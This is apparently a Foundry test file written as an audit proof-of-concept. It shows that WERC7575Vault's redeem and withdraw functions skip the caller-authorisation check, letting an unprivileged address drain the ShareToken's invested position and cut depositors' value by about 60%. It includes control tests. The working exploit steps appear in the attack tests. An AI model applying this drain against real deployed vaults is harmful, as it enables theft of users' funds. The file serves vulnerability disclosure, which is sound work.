// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

import {ERC7575VaultUpgradeable} from "../../src/ERC7575VaultUpgradeable.sol";
import {ShareTokenUpgradeable} from "../../src/ShareTokenUpgradeable.sol";
import {WERC7575ShareToken} from "../../src/WERC7575ShareToken.sol";
import {WERC7575Vault} from "../../src/WERC7575Vault.sol";
import {MockAsset} from "../MockAsset.sol";
import {ERC1967Proxy} from "@openzeppelin/contracts/proxy/ERC1967/ERC1967Proxy.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {Test, console} from "forge-std/Test.sol";

/**
 * GEC-H1: WERC7575Vault.redeem/withdraw never authorise msg.sender against `owner`.
 * Anyone can burn ShareTokenUpgradeable's settlement shares (which carry the validator-granted
 * self-allowance needed by withdrawFromInvestment) and send the underlying assets to themselves.
 *
 * Setup mirrors test/CompleteFlowWalkthrough.t.sol (real WERC7575 investment layer, real investAssets,
 * validator permit for the ShareToken self-allowance). The only mock is the ERC20 asset (MockAsset).
 */
contract GEC_H1_Test is Test {
    ERC7575VaultUpgradeable vault;
    ShareTokenUpgradeable shareToken;
    MockAsset asset;
    WERC7575Vault investmentVault;
    WERC7575ShareToken investmentShareToken;

    address owner = makeAddr("owner");
    address alice = makeAddr("alice");
    address bob = makeAddr("bob");
    address investmentManager = makeAddr("investmentManager");
    address validator = makeAddr("validator");
    address attacker = makeAddr("attacker"); // never KYC'd anywhere

    uint256 constant DEPOSIT = 1000e18;
    uint256 constant INVEST = 600e18;

    function setUp() public {
        vm.startPrank(owner);
        asset = new MockAsset();
        investmentShareToken = new WERC7575ShareToken("Investment USD", "iUSD");
        investmentVault = new WERC7575Vault(address(asset), investmentShareToken);
        investmentShareToken.registerVault(address(asset), address(investmentVault));
        investmentShareToken.setValidator(validator);
        investmentShareToken.setKycAdmin(validator);
        investmentShareToken.setRevenueAdmin(validator);

        ShareTokenUpgradeable stImpl = new ShareTokenUpgradeable();
        shareToken = ShareTokenUpgradeable(
            address(new ERC1967Proxy(address(stImpl), abi.encodeWithSelector(ShareTokenUpgradeable.initialize.selector, "Shares", "SHR", owner)))
        );
        ERC7575VaultUpgradeable vImpl = new ERC7575VaultUpgradeable();
        vault = ERC7575VaultUpgradeable(
            address(new ERC1967Proxy(address(vImpl), abi.encodeWithSelector(ERC7575VaultUpgradeable.initialize.selector, IERC20(address(asset)), address(shareToken), owner)))
        );
        shareToken.registerVault(address(asset), address(vault));
        shareToken.setInvestmentManager(investmentManager);
        shareToken.setInvestmentShareToken(address(investmentShareToken));
        vm.stopPrank();

        vm.startPrank(validator);
        investmentShareToken.setKycVerified(address(shareToken), true);
        investmentShareToken.setKycVerified(bob, true); // a KYC'd settlement holder, used in the control
        vm.stopPrank();

        asset.mint(alice, DEPOSIT);

        // Alice deposits 1000 through the async flow
        vm.startPrank(alice);
        asset.approve(address(vault), DEPOSIT);
        vault.requestDeposit(DEPOSIT, alice, alice);
        vm.stopPrank();
        vm.prank(investmentManager);
        vault.fulfillDeposit(alice, DEPOSIT);
        vm.prank(alice);
        vault.deposit(DEPOSIT, alice);

        // Investment manager invests 600 (real investAssets) and the validator grants the
        // ShareToken its self-allowance, exactly as the sponsor's flow test does.
        vm.prank(investmentManager);
        vault.investAssets(INVEST);
        _validatorSelfPermit(address(shareToken), type(uint256).max);
    }

    function _validatorSelfPermit(address holder, uint256 value) internal {
        uint256 deadline = block.timestamp + 1 hours;
        bytes32 structHash = keccak256(
            abi.encode(
                keccak256("Permit(address owner,address spender,uint256 value,uint256 nonce,uint256 deadline)"),
                holder,
                holder,
                value,
                investmentShareToken.nonces(holder),
                deadline
            )
        );
        bytes32 digest = keccak256(abi.encodePacked("\x19\x01", investmentShareToken.DOMAIN_SEPARATOR(), structHash));
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(uint256(keccak256("validator")), digest);
        investmentShareToken.permit(holder, holder, value, deadline, v, r, s);
    }

    /// Alice redeems everything; returns assets she actually receives.
    function _aliceFullExit() internal returns (uint256 received) {
        uint256 aliceShares = shareToken.balanceOf(alice);
        vm.prank(alice);
        vault.requestRedeem(aliceShares, alice, alice);
        vm.prank(investmentManager);
        uint256 owed = vault.fulfillRedeem(alice, aliceShares);
        // Pull back whatever is still invested (if anything) to fund the claim
        if (investmentShareToken.balanceOf(address(shareToken)) > 0) {
            vm.prank(investmentManager);
            vault.withdrawFromInvestment(owed);
        }
        console.log("alice owed by fulfillRedeem", owed);
        // Claim what is owed, capped at vault liquidity (the virtual-offset rounding can overshoot by dust)
        uint256 bal = asset.balanceOf(address(vault));
        uint256 claim = owed < bal ? owed : bal;
        uint256 before = asset.balanceOf(alice);
        vm.prank(alice);
        vault.withdraw(claim, alice, alice);
        received = asset.balanceOf(alice) - before;
    }

    // ------------------------------------------------------------------ attack

    function test_GEC_H1_unprivilegedAttackerDrainsInvestedPosition() public {
        assertEq(investmentShareToken.balanceOf(address(shareToken)), INVEST, "invested position");
        assertEq(asset.balanceOf(address(investmentVault)), INVEST, "investment vault liquidity");
        assertFalse(investmentShareToken.isKycVerified(attacker), "attacker is NOT KYC'd");
        assertEq(investmentShareToken.allowance(address(shareToken), attacker), 0, "attacker has no allowance");

        (uint256 supplyBefore, uint256 navBefore) = shareToken.getCirculatingSupplyAndAssets();
        assertEq(navBefore, DEPOSIT * 1e0, "NAV before = 1000e18");
        uint256 aliceValueBefore = vault.convertToAssets(shareToken.balanceOf(alice));
        console.log("NAV before            ", navBefore);
        console.log("alice value before    ", aliceValueBefore);

        // ATTACK: arbitrary EOA, no KYC, no approval
        uint256 stolenShares = investmentShareToken.balanceOf(address(shareToken));
        vm.prank(attacker);
        uint256 got = investmentVault.redeem(stolenShares, attacker, address(shareToken));

        (uint256 supplyAfter, uint256 navAfter) = shareToken.getCirculatingSupplyAndAssets();
        uint256 aliceValueAfter = vault.convertToAssets(shareToken.balanceOf(alice));
        console.log("attacker gain         ", asset.balanceOf(attacker));
        console.log("NAV after             ", navAfter);
        console.log("alice value after     ", aliceValueAfter);

        // IMPACT
        assertEq(got, INVEST, "redeem returned invested principal");
        assertEq(asset.balanceOf(attacker), INVEST, "attacker gained 600 assets");
        assertEq(investmentShareToken.balanceOf(address(shareToken)), 0, "invested position wiped");
        assertEq(shareToken.getInvestedAssets(), 0, "getInvestedAssets = 0");
        assertEq(supplyAfter, supplyBefore, "circulating supply unchanged");
        assertEq(navBefore - navAfter, INVEST, "NAV dropped by exactly the stolen 600e18");
        assertLt(aliceValueAfter, aliceValueBefore * 41 / 100, "share price fell ~60%");

        // Investment manager can no longer divest: nothing left
        vm.prank(investmentManager);
        vm.expectRevert();
        vault.withdrawFromInvestment(INVEST);

        // Legitimate user's later redemption: only the 400 that stayed idle
        uint256 received = _aliceFullExit();
        console.log("alice received        ", received);
        assertApproxEqAbs(received, DEPOSIT - INVEST, 1e6, "alice gets ~400");
        assertApproxEqAbs(DEPOSIT - received, INVEST, 1e6, "alice lost ~600 (== attacker gain)");
    }

    /// Same theft via withdraw(assets, receiver, owner)
    function test_GEC_H1_viaWithdraw() public {
        vm.prank(attacker);
        investmentVault.withdraw(INVEST, attacker, address(shareToken));
        assertEq(asset.balanceOf(attacker), INVEST);
        assertEq(investmentShareToken.balanceOf(address(shareToken)), 0);
    }

    // ---------------------------------------------------------------- controls

    /// Control 1: no attack -> Alice's full exit returns her 1000 (investment fully recoverable).
    function test_control_noAttack_aliceRecoversEverything() public {
        uint256 received = _aliceFullExit();
        console.log("alice received (no attack)", received);
        assertApproxEqAbs(received, DEPOSIT, 1e6, "alice gets ~1000 without the attack");
    }

    /// Control 2: the token-level path enforces caller allowance - attacker (even KYC'd as receiver)
    /// cannot transferFrom the ShareToken's settlement shares despite the self-allowance.
    function test_control_transferFromRequiresCallerAllowance() public {
        vm.prank(validator);
        investmentShareToken.setKycVerified(attacker, true);
        vm.prank(attacker);
        vm.expectRevert();
        investmentShareToken.transferFrom(address(shareToken), attacker, INVEST);
        assertEq(investmentShareToken.balanceOf(address(shareToken)), INVEST);
    }

    /// Control 3: a settlement holder WITHOUT a self-allowance cannot be redeemed by a third party;
    /// once the validator grants the (by-design required) self-allowance, any third party can.
    function test_control_holderWithoutSelfAllowanceIsSafe_thenNot() public {
        asset.mint(bob, 100e18);
        vm.startPrank(bob);
        asset.approve(address(investmentVault), 100e18);
        investmentVault.deposit(100e18, bob);
        vm.stopPrank();

        vm.prank(attacker);
        vm.expectRevert();
        investmentVault.redeem(100e18, attacker, bob);
        assertEq(investmentShareToken.balanceOf(bob), 100e18);

        _validatorSelfPermit(bob, 100e18);
        vm.prank(attacker);
        investmentVault.redeem(100e18, attacker, bob);
        assertEq(asset.balanceOf(attacker), 100e18, "bob's self-allowanced balance stolen");
        assertEq(investmentShareToken.balanceOf(bob), 0);
    }
}
